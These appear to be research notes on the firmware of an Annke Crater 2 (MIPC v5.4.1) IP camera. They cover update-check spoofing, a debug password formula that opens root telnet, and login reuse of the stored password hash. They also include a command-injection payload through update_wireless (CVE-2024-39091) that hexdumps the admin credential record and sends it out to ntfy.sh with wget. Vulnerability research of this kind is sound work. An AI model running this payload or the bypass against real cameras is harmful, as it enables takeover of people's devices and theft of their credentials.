# MIPC v5.4.x (fh885x) — 2026 Phase Notes

Laboratory camera (IP and SN generalized for privacy).

## Device identity

| Field | Value |
|---|---|
| Firmware | `v5.4.1.240223135121` (build 2024-02-23 13:51:21) |
| SoC | `fh8852v201` (`cpu_type=fh8852v201`) |
| `os_ver` (platform) | `fh885x` |
| Kernel | Linux 4.9.129, `#2 PREEMPT Mon Jan 29 10:53:29 CST 2024`, armv7l |
| BusyBox | 1.31.1 (2022-04-12) |
| Flash | 64 MB (`allmem=0x4000000`), rootfs squashfs on loop, `/mnt/mtd` jffs2 |
| Model | `f300` (Annke Crater 2) |

## Firmware layout (new, per-component)

`/mnt/mtd/firmware/<component>` contains the active package name, e.g.:

```
project-169fbe9ba9efdf4fd7c8a31663e04987
rootfs-05f4ea3a4c1a1ee68a383c741c9c1172
kernel-654fa11a7a5692aebd0d468c87f4ad95
```

Each `/mnt/mtd/pkgs/<comp>-<hash>/` contains `md5.list`, `VERIFY_OK` and the binary.
`/mnt/mtd/versions/<ver>/ver.info` describes the DCM path:

```json
{dcm_path_prefix:"dcm/ipc",ver:"v5.4.1.240223135121",platform:"fh885x",
 dcm_path:"dcm/ipc/fh885x/v5.4.1.240223135121"}
```

`ver.spec.files` lists the packages and their md5 values (`project`, `rootfs`, `kernel`,
`boot-885x`, `wifi-8188fu`, `sensor-gc3003`, `safemode`, `language-*`, …).

## Components analyzed (not included in this repository)

The binaries are **not distributed here**. Only sizes and hashes are documented as an
integrity reference:

| File | Bytes | MD5 |
|---|---|---|
| `project.bin` (squashfs, 333 entries) | 2,985,984 | `9467963aedce30c2d1403dcf4166ad75` |
| `rootfs.bin` (squashfs, 113 entries) | 1,445,888 | `e937559cd73a9232d512ad617b4b8b21` |
| `uImage` | 2,016,496 | `60f09756d5fc8227b107047b8c1cb149` |
| `wifi.bin` | 528,384 | — |
| `safemode.bin` | 200,704 | — |
| `language.bin` | 106,496 | — |
| `sensor.bin` | 16,384 | — |
| `mipc_project.bin.bin` (`mipc` ELF) | 6,354,740 | — |

The v5.4.1 `mipc` ELF **still contains** `update_wireless` and the
`echo %s >> /mnt/mtd/wireless_cfg` format → CVE-2024-39091 is present in build
`240223135121`.

## Patched version

- ASEC advisory (2024-08-19) and CVE-2024-39091: patched framework
  **`5.4.1.240424171021`** (build 2024-04-24 17:10:21).
- The patched build is not distributed through the MIPC cloud:
  `ccm_upgrade_get check=1` returns `valid_ver = <current version>` on both
  `240223135121` and `220720153621`. That field is not a "latest version" oracle.
- The newest version observed in the field is `v5.4.1.240223135121`; no
  `v5.4.2+`, `v5.5` or `v6.x` is known.

## Cloud update check and version spoofing (2026-12)

`ccm_upgrade_get check=1` asks the vendor cloud and returns `_valid_ver` / `valid_ver`.
In practice the cloud echoes the device's current version rather than a "latest
available" build:

| Reported version | `img_ver` | `prj_ver` | `_valid_ver` |
|---|---|---|---|
| `v5.4.1.240223135121` (real) | 240223 | 240223 | `[240223]` |
| `v5.4.1.221222153318` (spoofed) | 221222 | 221222 | empty |
| `v5.4.1.231010180421` (spoofed) | 231010 | 231010 | `[231010]` |

No update was offered from any spoofed build (`img_url`/`patch_url` never
appeared), so spoofing does not expose a real DCM URL or the `240424171021` build.

**Spoofing technique:** `/etc/init.d/rc.devup` executes `/mnt/mtd/dev_data/dev_init.sh`
when that file exists and is executable. A wrapper script there bind-mounted a fake
`buildinfo.xml` over `/project/buildinfo.xml` and
`/project/apps/app/ipc/data/default/buildinfo.xml`, plus fake `factory_version` and
`/etc/project_version`, before running the stock `/etc/init.d/dev_init.sh`. This
changes the reported `prj_ver`/`img_ver` across reboots. Everything was restored
afterwards.

**Captured baseline request:** using `/mnt/mtd/flag_debug_testmode` (which points the
downloader at the local test server `http://10.1.0.10:9090`) and a capture `telnetd`
on that address, the camera was seen requesting:

```
GET /dcm/device/ipc/fh885x/v5.4.1.240223135121/baseline/ipc_pack_img_v5.4.1.240223135121.bin.8733bu.fh8852v201 HTTP/1.0
User-Agent: Wget/1.11.4
```

The path was tested against the signal server and other candidate hosts/ports
(HTTP and HTTPS), including the patched `240424171021` variant, but returned 404 for
every build probed. The DCM server that actually serves the files is only handed to
the camera when the cloud offers an update, which never happened.

## Debug password and `telnet_on`

The `ccm_debug_m` debug password is
`md5_hex(devid + ctx + pass.mp + pass.up)`, where the prompt is `devid@ctx@m@u`.
With that password, `dmethod=telnet_on` opens the debug telnet on port 9527
(`root` / same password) **without** triggering the `update_wireless` crash.

## Password-less login (authentication bypass)

MIPC **forces the user to set an admin password during initial setup**, so a
commissioned device has no usable factory default. The stored value is a one-way
MD5; once the record is read (root shell or flash dump), it can be used to
authenticate without the plaintext password. This is not a standalone remote
bypass: it requires prior file access.

The `cacs_login_req` protocol sends `DES-CBC(md5(password))` with
`key = md5(share_key)[:8]`, IV 0. The device stores the **raw** `md5(password)` in:

```
/mnt/mtd/ipc_data/dps/cacs/61646d696e02   ("admin" + 0x02)
```

Reading that record (16 B before `AutoAdd`) allows logging in as admin
**without knowing the password**:

1. `hexdump` the record → extract the 16 md5 bytes.
2. `DES-CBC` those 16 bytes with the DH session key.
3. `cacs_login_req` with `user = SN` (or `admin`).

Successfully tested on `192.168.1.100` and `192.168.1.101`.

## Exfiltration on cameras behind NAT

The camera's `busybox wget` **does not support HTTPS**, but `http://ntfy.sh` works over
plain HTTP. Payload injected through `update_wireless`:

```sh
;X=$(hexdump -v -e '1/1 "%02x"' /mnt/mtd/ipc_data/dps/cacs/61646d696e02);\
wget -q -O- "http://ntfy.sh/<topic>/publish?message=$X";#
```

and read with `GET http://ntfy.sh/<topic>/json?poll=1`. It works on any camera with the
HTTP port exposed, even when 9555 is closed by NAT.

## Reproduce

- `tools/v54_probe_host.py <ip> <port>` — RCE + telnetd + login + update check.
- `tools/v54_exfil_probe.py <ip> <port>` — RCE + ntfy exfil + login + update check.
- `tools/v54_upgrade.py` — login with the stored md5 + `ccm_upgrade_get`.
- `tools/grab_hex.py <path> <output> <timeout>` — extract via `hexdump` (no base64/nc).
